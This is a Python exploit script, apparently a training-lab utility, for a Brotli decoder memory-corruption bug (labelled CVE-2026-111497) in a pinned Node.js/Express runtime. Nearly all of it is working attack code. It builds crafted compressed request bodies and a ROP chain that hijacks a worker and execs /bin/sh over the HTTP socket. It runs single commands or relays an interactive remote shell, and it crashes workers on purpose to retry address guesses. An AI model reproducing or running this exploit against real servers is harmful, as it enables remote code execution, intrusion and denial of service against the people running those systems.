#!/usr/bin/env python3
"""Node2Shell (CVE-2026-111497) lab utility — command execution driver.

Drives the Brotli streaming-decoder out-of-bounds write in the pinned lab
runtime (Node.js v24.22.0, Express 5.3.0 / body-parser 2.4.0) and executes a
shell command through the hijacked worker, returning its output over the same
HTTP connection.

The decoder bug (DecodeBlockTypeAndLength returning BROTLI_FALSE on an invalid
block switch) lets a crafted `Content-Encoding: br` request body corrupt the
decoder's saved state. A first metablock stages a ROP payload into the decode
ring buffer; a second record rewrites the decoder position so the resumed copy
sprays that payload onto the libuv worker's saved return address. The hijacked
frame pivots, dup2()'s the request socket onto the shell's stdin, and execs
/bin/sh; the command then runs with its output returned on the socket.

Placement depends on the process's address-space layout, so a missed guess
crashes the worker. The restart supervisor starts a fresh process and this
utility retries automatically.

Usage:
    python3 poc_111497.py -u http://MACHINE_IP:3000 -c 'id'
    python3 poc_111497.py -u http://MACHINE_IP:3000 -i          # interactive shell
"""
from __future__ import annotations

import argparse
import hashlib
import re
import secrets
import socket
import struct
import sys
import threading
import time
import urllib.parse

# ---------------------------------------------------------------------------
# Pinned lab profile — Node.js v24.22.0 linux-x64 (non-PIE), Express 5.3.0 /
# body-parser 2.4.0, one libuv worker, restart supervisor. These constants are
# calibrated for the shipped lab image; changing the runtime invalidates them.
# ---------------------------------------------------------------------------
TRIGGER_SHA256 = "b7a6508eb39ef57ae5e3fdf9aa85540071a06eff5d5b5a2d359fc8e1768e4df4"
PREFIX_SIZE = 1031
COPY_SOURCE_OFFSET = 0x367
COMMAND_BLOCK_EXTRA = 0xFFFFFF
SECOND_STAGE_SIZE = 256
STAGE_DELAY_SECONDS = 0.5
RESTART_TIMEOUT_SECONDS = 8.0
DEFAULT_ATTEMPTS = 50
DEFAULT_TIMEOUT = 30.0
DEFAULT_FD = 22
STAGED_POSITION = 0x137ED748

# node binary gadgets (ELF EXEC: fixed addresses)
G_MOV_RAX_RDI = 0x816750       # mov rax, rdi ; ret
G_PIVOT_RSP = 0x1FB97F8        # lea rsp, [rax+0x30] ; ret
G_POP_RSI = 0x8A604E           # pop rsi ; ret
G_STORE_RDI88 = 0x8BD991       # add rdi, 0x88 ; xor eax, eax ; mov [rsi], rdi ; ret
G_POP_RBX = 0x7F6143           # pop rbx ; ret
G_POP_RDI = 0x94FE4D           # pop rdi ; ret
G_DUP2_PLT = 0x74D7F0          # dup2@plt
G_EXECVP_SITE = 0x1A3EBEC      # mov rsi,[rbx+0x10] ; mov rdi,[rbx+8] ; call execvp
BSS_SCRATCH = 0x6BDFB00        # writable .bss used by the chain
SHELL_PATH = b"/bin/sh\0"

ID_OUTPUT = re.compile(r"uid=\d+(?:\([^)\r\n]+\))?\s+gid=\d+")


class Bits:
    """Least-significant-bit-first writer for Brotli stream fields."""

    def __init__(self) -> None:
        self.data = bytearray()
        self.value = 0
        self.used = 0

    def put(self, value: int, count: int) -> None:
        for bit_index in range(count):
            self.value |= ((value >> bit_index) & 1) << self.used
            self.used += 1
            if self.used == 8:
                self.data.append(self.value)
                self.value = 0
                self.used = 0

    def aligned(self, value: bytes) -> None:
        if self.used:
            raise ValueError("writer is not byte-aligned")
        self.data.extend(value)

    def finish(self) -> bytes:
        if self.used:
            self.data.append(self.value)
            self.value = 0
            self.used = 0
        return bytes(self.data)


def one_symbol_tree(bits: Bits, alphabet_size: int, symbol: int) -> None:
    bits.put(1, 2)
    bits.put(0, 2)
    bits.put(symbol, (alphabet_size - 1).bit_length())


def varlen_u8(bits: Bits, value: int) -> None:
    if value == 0:
        bits.put(0, 1)
        return
    bits.put(1, 1)
    if value == 1:
        bits.put(0, 3)
        return
    width = value.bit_length() - 1
    bits.put(width, 3)
    bits.put(value - (1 << width), width)


def _armed_metablock(bits: Bits, command_block_extra: int, distance_extra: int) -> None:
    """Emit the metablock that arms the invalid block switch and the long run
    of copy commands with the tuned back-reference distance."""
    bits.put(0, 1)
    bits.put(2, 2)
    bits.put(command_block_extra, 24)
    bits.put(0, 1)
    varlen_u8(bits, 0)
    varlen_u8(bits, 1)
    one_symbol_tree(bits, 4, 0)
    one_symbol_tree(bits, 26, 25)
    bits.put(command_block_extra, 24)
    varlen_u8(bits, 0)
    bits.put(3, 6)
    bits.put(0, 2)
    varlen_u8(bits, 0)
    varlen_u8(bits, 0)
    one_symbol_tree(bits, 256, 0)
    one_symbol_tree(bits, 704, 130)
    one_symbol_tree(bits, 704, 130)
    one_symbol_tree(bits, 400, 184)

    command_count = 1 << 24
    completed = 0
    while bits.used and completed < command_count:
        bits.put(distance_extra, 11)
        completed += 1
    group = Bits()
    for _ in range(8):
        group.put(distance_extra, 11)
    group_bytes = group.finish()
    groups, tail = divmod(command_count - completed, 8)
    bits.aligned(group_bytes * groups)
    for _ in range(tail):
        bits.put(distance_extra, 11)


def build_trigger_stream() -> bytes:
    """Malformed stream used to crash the current worker and force a fresh,
    freshly-randomized process from the restart supervisor."""
    bits = Bits()
    bits.put(1, 1)
    bits.put(0, 3)
    bits.put(2, 3)
    _armed_metablock(bits, COMMAND_BLOCK_EXTRA, 4)
    return bits.finish()


def build_exploit_stream(prefix: bytes) -> bytes:
    """Stage one: an uncompressed metablock that copies the ROP prefix into the
    decode ring, then the armed metablock whose resumed copies do the write."""
    if len(prefix) > 0x10000:
        raise ValueError("prefix too large")
    bits = Bits()
    bits.put(1, 1)
    bits.put(0, 3)
    bits.put(2, 3)
    bits.put(0, 1)
    bits.put(0, 2)
    bits.put(len(prefix) - 1, 16)
    bits.put(1, 1)
    if bits.used:
        bits.put(0, 8 - bits.used)
    bits.aligned(prefix)
    _armed_metablock(bits, COMMAND_BLOCK_EXTRA, (len(prefix) + 32) // 8)
    return bits.finish()


def build_position_record(pos: int, size: int) -> bytes:
    """Stage two: the overflow record that rewrites the decoder position so the
    resumed copy writes the staged payload at the chosen address."""
    if size < 27:
        raise ValueError("position record too small")
    record = bytearray(size)
    record[7] = 8
    struct.pack_into("<i", record, 15, pos)
    struct.pack_into("<I", record, 19, 0x7FFFFFFF)
    struct.pack_into("<I", record, 23, 0x7FFFFFFF)
    return bytes(record)


def build_rop_prefix(fd: int) -> bytes:
    """1031-byte decode-ring payload: stack pivot plus a ROP chain that points
    the worker socket at the shell's stdin and execs /bin/sh."""
    prefix = bytearray(PREFIX_SIZE)
    source = COPY_SOURCE_OFFSET
    struct.pack_into("<QQ", prefix, source, G_MOV_RAX_RDI, G_PIVOT_RSP)
    chain = (
        G_POP_RSI, BSS_SCRATCH + 8,
        G_STORE_RDI88,       # [bss+8] = &"/bin/sh"
        G_POP_RBX, BSS_SCRATCH,
        G_POP_RDI, fd,
        G_POP_RSI, 0,        # dup2(fd, 0): socket becomes the shell's stdin
        G_DUP2_PLT,
        G_EXECVP_SITE,       # execvp("/bin/sh", NULL)
    )
    struct.pack_into("<" + "Q" * len(chain), prefix, source + 0x30, *chain)
    path_offset = source + 0x88
    if path_offset + len(SHELL_PATH) > len(prefix):
        raise ValueError("shell path falls outside the staged prefix")
    prefix[path_offset : path_offset + len(SHELL_PATH)] = SHELL_PATH
    return bytes(prefix)


def build_exploit_stages(fd: int, position: int) -> tuple[bytes, bytes]:
    first = build_exploit_stream(build_rop_prefix(fd)) + b"\x00" * 3
    second = build_position_record(position, SECOND_STAGE_SIZE)
    return first, second


def build_trigger_stages() -> tuple[bytes, bytes]:
    stream = build_trigger_stream()
    digest = hashlib.sha256(stream).hexdigest()
    if digest != TRIGGER_SHA256:
        raise RuntimeError(f"trigger stream digest mismatch: {digest}")
    return stream + b"\x00" * 3, build_position_record(0x7FFFFFFF, 127)


def chunked(data: bytes) -> bytes:
    return f"{len(data):x}\r\n".encode("ascii") + data + b"\r\n"


class Target:
    def __init__(self, url: str, timeout: float, verbose: bool = False) -> None:
        parsed = urllib.parse.urlsplit(url)
        if parsed.scheme != "http" or not parsed.hostname:
            raise ValueError("target URL must be http://host:port")
        self.host = parsed.hostname
        self.port = parsed.port or 80
        self.timeout = timeout
        self.verbose = verbose

    def log(self, message: str) -> None:
        if self.verbose:
            print(message, flush=True)

    def connect(self) -> socket.socket:
        connection = socket.create_connection((self.host, self.port), 10.0)
        connection.settimeout(self.timeout)
        return connection

    def healthy(self, timeout: float | None = None) -> bool:
        try:
            with self.connect() as connection:
                connection.settimeout(timeout or min(self.timeout, 2.0))
                connection.sendall(
                    b"GET /health HTTP/1.1\r\n"
                    + f"Host: {self.host}\r\n".encode("ascii")
                    + b"Connection: close\r\n\r\n"
                )
                response = connection.recv(256)
            return response.startswith(b"HTTP/1.1 200") and b"PONG" in response
        except OSError:
            return False

    def wait_healthy(self, deadline_seconds: float) -> bool:
        deadline = time.monotonic() + deadline_seconds
        while time.monotonic() < deadline:
            if self.healthy():
                return True
            time.sleep(0.1)
        return False

    def crash_worker(self) -> None:
        first, second = build_trigger_stages()
        headers = self._upload_headers()
        try:
            with self.connect() as connection:
                connection.sendall(headers + chunked(first))
                time.sleep(STAGE_DELAY_SECONDS)
                try:
                    connection.sendall(chunked(second) + b"0\r\n\r\n")
                except OSError:
                    pass
                try:
                    connection.recv(256)
                except OSError:
                    pass
        except OSError:
            pass

    def _upload_headers(self) -> bytes:
        return (
            b"POST /upload HTTP/1.1\r\n"
            + f"Host: {self.host}\r\n".encode("ascii")
            + b"Content-Type: application/json\r\n"
            b"Content-Encoding: br\r\n"
            b"Transfer-Encoding: chunked\r\n"
            b"Connection: close\r\n\r\n"
        )

    def land_shell(self, first: bytes, second: bytes) -> socket.socket | None:
        """One exploit attempt. On success returns a live socket whose peer is a
        /bin/sh reading from and writing to this connection; None on a miss.

        The hijacked chain dup2()'s the socket onto the shell's stdin only, so
        the first thing sent is `exec 1>&0 2>&0` to put stdout/stderr on the
        same socket. A probe marker then confirms the shell really took over
        (a missed guess just crashes the worker and never echoes it back).
        """
        marker = f"__SH_{secrets.token_hex(8)}__"
        try:
            connection = self.connect()
        except OSError:
            return None
        try:
            connection.sendall(self._upload_headers() + chunked(first))
            time.sleep(STAGE_DELAY_SECONDS)
            try:
                connection.sendall(chunked(second) + b"0\r\n\r\n")
            except OSError:
                pass
            time.sleep(0.3)
            try:
                connection.sendall(b"exec 1>&0 2>&0\n" + f"echo {marker}\n".encode())
            except OSError:
                connection.close()
                return None
            connection.settimeout(min(self.timeout, 6.0))
            seen = bytearray()
            try:
                while len(seen) < 8192:
                    part = connection.recv(4096)
                    if not part:
                        break
                    seen.extend(part)
                    if marker.encode() in seen:
                        return connection
            except OSError:
                pass
        except OSError:
            pass
        connection.close()
        return None

    def run_command(self, first: bytes, second: bytes, command: str) -> str | None:
        """Land a shell, run one command, return its output; None on a miss."""
        connection = self.land_shell(first, second)
        if connection is None:
            return None
        end = f"__END_{secrets.token_hex(8)}__"
        try:
            connection.sendall(f"{command}\necho {end}\nexit\n".encode())
            connection.settimeout(min(self.timeout, 10.0))
            data = bytearray()
            while len(data) < 1 << 20:
                part = connection.recv(4096)
                if not part:
                    break
                data.extend(part)
                if end.encode() in data:
                    break
        except OSError:
            return None
        finally:
            connection.close()
        text = data.decode("latin-1", "replace")
        return text.split(end)[0].strip("\r\n") if end in text else text.strip("\r\n")

    def interactive(self, first: bytes, second: bytes) -> bool:
        """Land a shell and relay the local terminal to it; True on a miss-free
        session. Students use this to enumerate and escalate."""
        connection = self.land_shell(first, second)
        if connection is None:
            return False
        print("[+] shell landed — interactive session (type commands; Ctrl-C to quit)", flush=True)
        connection.settimeout(None)
        stop = False

        def pump() -> None:
            while not stop:
                try:
                    part = connection.recv(4096)
                except OSError:
                    break
                if not part:
                    break
                sys.stdout.write(part.decode("latin-1", "replace"))
                sys.stdout.flush()

        reader = threading.Thread(target=pump, daemon=True)
        reader.start()
        try:
            for line in sys.stdin:
                connection.sendall(line.encode())
            time.sleep(0.6)  # let the reader drain trailing output on stdin EOF
        except (OSError, KeyboardInterrupt):
            pass
        finally:
            stop = True
            connection.close()
        return True


def exploit(
    target: Target,
    attempts: int,
    fd: int,
    position: int,
    command: str | None,
    interactive: bool,
) -> str | None:
    """Retry fresh workers until a guess lands. In command mode returns the
    command output; in interactive mode drops into a shell and returns None."""
    first, second = build_exploit_stages(fd, position)
    for attempt in range(1, attempts + 1):
        if not target.wait_healthy(RESTART_TIMEOUT_SECONDS):
            raise RuntimeError("target did not become healthy for a fresh attempt")
        target.log(f"attempt {attempt}/{attempts} staged_position={position:#x}")
        if interactive:
            if target.interactive(first, second):
                return None
        else:
            output = target.run_command(first, second, command or "id")
            if output is not None:
                target.log(f"command executed on attempt {attempt}")
                return output
        if attempt < attempts:
            target.crash_worker()
    raise RuntimeError(f"shell did not land after {attempts} attempts")


def main() -> int:
    parser = argparse.ArgumentParser(description="Node2Shell (CVE-2026-111497) lab utility")
    parser.add_argument("-u", "--url", required=True, help="http://MACHINE_IP:3000")
    parser.add_argument("-c", "--command", help="run a single shell command and print its output")
    parser.add_argument("-i", "--interactive", action="store_true",
                        help="drop into an interactive shell after landing")
    parser.add_argument("--attempts", type=int, default=DEFAULT_ATTEMPTS)
    parser.add_argument("--fd", type=int, default=DEFAULT_FD)
    parser.add_argument("--position", type=lambda v: int(v, 0), default=STAGED_POSITION)
    parser.add_argument("--timeout", type=float, default=DEFAULT_TIMEOUT)
    parser.add_argument("-v", "--verbose", action="store_true")
    args = parser.parse_args()

    if not args.command and not args.interactive:
        parser.error("supply -c COMMAND or -i for an interactive shell")
    if not 1 <= args.attempts <= 100:
        parser.error("--attempts must be between 1 and 100")

    target = Target(args.url, args.timeout, args.verbose)
    try:
        output = exploit(
            target, args.attempts, args.fd, args.position, args.command, args.interactive
        )
    except (RuntimeError, ValueError) as error:
        print(f"FAIL: {error}", file=sys.stderr)
        return 1
    if output is not None:
        print(output)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
